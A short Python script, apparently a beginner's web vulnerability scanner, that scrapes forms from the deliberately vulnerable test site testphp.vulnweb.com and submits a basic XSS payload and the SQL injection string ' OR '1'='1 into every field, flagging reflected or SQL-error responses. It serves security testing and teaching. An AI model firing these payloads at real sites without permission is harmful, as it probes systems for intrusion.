
import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin

url = "http://testphp.vulnweb.com/"

xss_payload = "<script>alert('XSS')</script>"
sqli_payload = "' OR '1'='1"

def get_forms(url):
    response = requests.get(url)
    soup = BeautifulSoup(response.content, "html.parser")
    return soup.find_all("form")

def get_form_details(form):
    details = {}
    action = form.attrs.get("action")
    method = form.attrs.get("method", "get").lower()
    inputs = []
    for input_tag in form.find_all("input"):
        input_type = input_tag.attrs.get("type", "text")
        input_name = input_tag.attrs.get("name")
        inputs.append({"type": input_type, "name": input_name})
    details["action"] = action
    details["method"] = method
    details["inputs"] = inputs
    return details

def submit_form(form_details, url, payload):
    target_url = urljoin(url, form_details["action"])
    data = {}
    for input in form_details["inputs"]:
        if input["name"]:
            data[input["name"]] = payload
    if form_details["method"] == "post":
        return requests.post(target_url, data=data)
    else:
        return requests.get(target_url, params=data)

forms = get_forms(url)
print(f"[+] Found {len(forms)} forms on {url}.")

for i, form in enumerate(forms, start=1):
    details = get_form_details(form)
    print(f"\n[+] Testing Form #{i}: {details}")

    
    response = submit_form(details, url, xss_payload)
    if xss_payload in response.text:
        print("🚨 Vulnerable to XSS!")

    response = submit_form(details, url, sqli_payload)
    if "sql" in response.text.lower() or "mysql" in response.text.lower():
        print("🚨 Vulnerable to SQL Injection!")
